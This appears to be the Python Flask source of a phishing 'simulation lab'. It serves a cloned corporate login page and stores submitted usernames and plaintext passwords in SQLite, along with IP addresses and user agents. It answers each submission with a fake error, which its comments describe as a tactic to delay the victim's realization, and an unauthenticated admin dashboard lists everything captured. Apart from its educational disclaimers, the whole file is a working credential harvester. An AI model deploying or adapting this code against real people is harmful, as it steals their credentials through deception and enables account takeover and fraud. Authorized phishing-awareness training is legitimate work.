"""
Educational Phishing Simulation Lab
WARNING: This project is strictly for educational purposes and authorized, controlled lab environments only.
Do NOT use this for malicious activities, unauthorized access, or any illegal purposes.
"""
from flask import Flask, render_template, request, redirect, url_for, flash
import sqlite3
import os
from datetime import datetime

app = Flask(__name__)
# Secret key for session management (e.g., flash messages)
app.secret_key = 'super_secret_educational_key_do_not_use_in_prod'

# Database configuration
DB_NAME = 'phish_lab.db'

def init_db():
    """Initialize the SQLite database to store captured credentials."""
    # Connect to the SQLite database. This creates the file if it doesn't exist.
    conn = sqlite3.connect(DB_NAME)
    cursor = conn.cursor()
    
    # Create a table for captured credentials if it doesn't already exist
    cursor.execute('''
        CREATE TABLE IF NOT EXISTS captured_creds (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            username TEXT NOT NULL,
            password TEXT NOT NULL,
            ip_address TEXT,
            user_agent TEXT,
            timestamp DATETIME DEFAULT CURRENT_TIMESTAMP
        )
    ''')
    conn.commit()
    conn.close()

@app.route('/', methods=['GET'])
def index():
    """Route for the main cloned login page."""
    # Render the simple login page mimicking a corporate portal
    return render_template('login.html')

@app.route('/login', methods=['POST'])
def login():
    """Route to handle the form submission from the login page."""
    # Capture the submitted credentials from the form
    username = request.form.get('username')
    password = request.form.get('password')
    
    # Capture additional context for educational awareness (e.g., how attackers track victims)
    ip_address = request.remote_addr
    user_agent = request.headers.get('User-Agent')
    
    # In a real phishing simulation, you would record this in a database
    if username and password:
        # Securely connect to the database
        conn = sqlite3.connect(DB_NAME)
        cursor = conn.cursor()
        
        # Insert the captured data into the local SQLite database
        # Note: In reality, storing plain-text passwords even in a lab should be done cautiously.
        # We do it here solely to demonstrate the concept of credential harvesting.
        cursor.execute('''
            INSERT INTO captured_creds (username, password, ip_address, user_agent)
            VALUES (?, ?, ?, ?)
        ''', (username, password, ip_address, user_agent))
        
        conn.commit()
        conn.close()
        
    # After submission, redirect educational targets to a benign page or show a controlled message.
    # Here, we redirect back to the login page with a fake error, a common tactic to make the user try again
    # or think it was a typo, delaying their realization.
    flash('Invalid username or password. Please try again.', 'error')
    return redirect(url_for('index'))

@app.route('/admin/dashboard')
def dashboard():
    """Route for the admin dashboard to view captured credentials."""
    # Connect to the database and retrieve all records
    conn = sqlite3.connect(DB_NAME)
    # Return rows as dictionary-like objects to easily access columns by name in the template
    conn.row_factory = sqlite3.Row 
    cursor = conn.cursor()
    
    cursor.execute('SELECT * FROM captured_creds ORDER BY timestamp DESC')
    records = cursor.fetchall()
    conn.close()
    
    # Render the dashboard template, passing the retrieved records
    return render_template('dashboard.html', records=records)

if __name__ == '__main__':
    # Initialize the database before starting the application
    init_db()
    # Run the Flask development server on localhost, port 5000
    # Accessible at http://127.0.0.1:5000/
    print("WARNING: Educational Phishing Simulation Lab.")
    print("Ensure this is only running in a controlled environment.")
    app.run(host='127.0.0.1', port=5000, debug=True)
